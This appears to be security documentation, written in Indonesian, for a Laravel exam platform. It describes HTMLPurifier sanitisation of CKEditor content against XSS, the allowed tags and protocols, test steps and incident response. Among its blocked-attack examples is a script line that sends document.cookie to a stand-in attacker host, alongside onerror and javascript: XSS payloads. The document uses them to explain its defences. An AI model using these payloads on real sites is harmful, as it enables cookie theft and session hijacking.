# Security Documentation - ASN Academy

## HTML Content Security

### Overview
Aplikasi ini menggunakan **CKEditor 5** untuk membuat konten soal ujian dengan formatting kaya (rich text). Untuk mencegah serangan **XSS (Cross-Site Scripting)**, semua output HTML disanitasi menggunakan **HTMLPurifier**.

---

## ⚠️ Risiko Keamanan

### Serangan XSS yang Dicegah:
1. **Injeksi JavaScript** melalui tag `<script>`
2. **Event handlers** berbahaya (`onclick`, `onerror`, dll)
3. **Protocol injection** (`javascript:`, `data:`, dll)
4. **Iframe injection** untuk phishing
5. **Form injection** untuk credential stealing

### Contoh Serangan yang Diblokir:

```html
<!-- ❌ AKAN DIBLOKIR -->
<script>fetch('https://hacker.com/steal?cookie=' + document.cookie)</script>
<img src="x" onerror="alert('XSS!')">
<a href="javascript:alert('XSS')">Click me</a>
<iframe src="https://phishing.com"></iframe>
```

---

## ✅ Implementasi Keamanan

### 1. HTMLPurifier Configuration

**File:** `app/Helpers/HtmlHelper.php`

**Tag yang Diizinkan:**
- Text formatting: `<p>`, `<strong>`, `<em>`, `<u>`, `<s>`, dll
- Headings: `<h1>` - `<h6>`
- Lists: `<ul>`, `<ol>`, `<li>`
- Images: `<img>` (hanya dari storage lokal)
- Tables: `<table>`, `<tr>`, `<td>`, dll
- Links: `<a>` (hanya `http://` dan `https://`)

**Atribut yang Diizinkan:**
- `style` (terbatas: color, font-size, text-align, dll)
- `href` (hanya http/https/mailto)
- `src` (hanya untuk gambar dari storage)
- `alt`, `title`, `width`, `height`

**Protocol yang Diblokir:**
- `javascript:` ❌
- `data:` ❌
- `vbscript:` ❌
- `file:` ❌

### 2. Fungsi Helper

#### `safe_html($html)`
Digunakan untuk **konten dari admin** (soal, pembahasan, opsi).

```php
// ✅ AMAN - Sanitasi XSS tapi pertahankan formatting
{!! safe_html($question->content) !!}
```

#### `safe_html_strict($html)`
Digunakan untuk **konten dari user biasa** (jika ada).

```php
// ✅ LEBIH KETAT - Hanya text formatting dasar
{!! safe_html_strict($userComment) !!}
```

---

## 🔒 Lapisan Keamanan

### Layer 1: Backend Sanitization (TryoutController)
```php
'text' => safe_html($question->content), // ✅ Sanitasi sebelum dikirim ke JS
```

### Layer 2: Blade Output Sanitization
```php
{!! safe_html($question->content) !!} // ✅ Sanitasi saat render
```

### Layer 3: CSP Headers (Recommended)
Tambahkan di `.env` atau middleware:
```
Content-Security-Policy: default-src 'self'; script-src 'self' cdn.ckeditor.com
```

---

## 📝 Cara Penggunaan

### ✅ BENAR:
```php
// Di Blade template
{!! safe_html($question->content) !!}
{!! safe_html($option->content) !!}
{!! safe_html($explanation->content) !!}

// Di Controller untuk JSON
'text' => safe_html($question->content)
```

### ❌ SALAH:
```php
// JANGAN GUNAKAN INI - RENTAN XSS!
{!! $question->content !!}
{{ $question->content }} // Ini escape HTML jadi tidak ada formatting
```

---

## 🧪 Testing Keamanan

### Test Manual:
1. **Buat soal** dengan JavaScript di CKEditor:
   ```html
   <script>alert('XSS Test')</script>
   <img src="x" onerror="alert('XSS')">
   ```

2. **Lihat hasil** - Harus **TIDAK ada alert** muncul

3. **Inspect HTML** - Tag `<script>` harus hilang:
   ```html
   <!-- Output yang aman: -->
   alert('XSS Test')
   <img src="x">
   ```

### Test dengan Console:
```javascript
// Buka browser console di halaman soal
// Tidak boleh ada error/warning XSS
console.log(document.querySelector('.prose-content').innerHTML);
```

---

## 🛡️ Best Practices

### 1. Kontrol Akses
- ✅ **Hanya admin** yang bisa membuat/edit soal
- ✅ Middleware `isAdmin` di semua route admin
- ✅ User biasa tidak punya akses ke CKEditor

### 2. Validasi Input
```php
// Di QuestionController
$validated = $request->validate([
    'content' => 'required|string|max:65535', // Batasi panjang
]);
```

### 3. Audit Log
```php
// Tambahkan logging untuk perubahan soal
Log::info('Question updated', [
    'user_id' => auth()->id(),
    'question_id' => $question->id,
    'ip' => request()->ip()
]);
```

### 4. Update Rutin
```bash
# Update HTMLPurifier secara berkala
composer update mews/purifier
```

---

## 🚨 Incident Response

Jika menemukan konten berbahaya:

1. **Segera blokir** user yang mencurigakan
2. **Audit database** untuk konten mencurigakan:
   ```sql
   SELECT * FROM questions WHERE content LIKE '%<script%';
   ```
3. **Sanitasi ulang** semua konten:
   ```php
   // Di tinker atau seeder
   Question::chunk(100, function($questions) {
       foreach($questions as $q) {
           $q->content = safe_html($q->content);
           $q->save();
       }
   });
   ```

---

## 📚 Referensi

- [HTMLPurifier Documentation](http://htmlpurifier.org/)
- [OWASP XSS Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [Laravel Security Best Practices](https://laravel.com/docs/12.x/security)
- [CKEditor Security](https://ckeditor.com/docs/ckeditor5/latest/features/security.html)

---

**Last Updated:** November 6, 2025  
**Maintainer:** ASN Academy Development Team
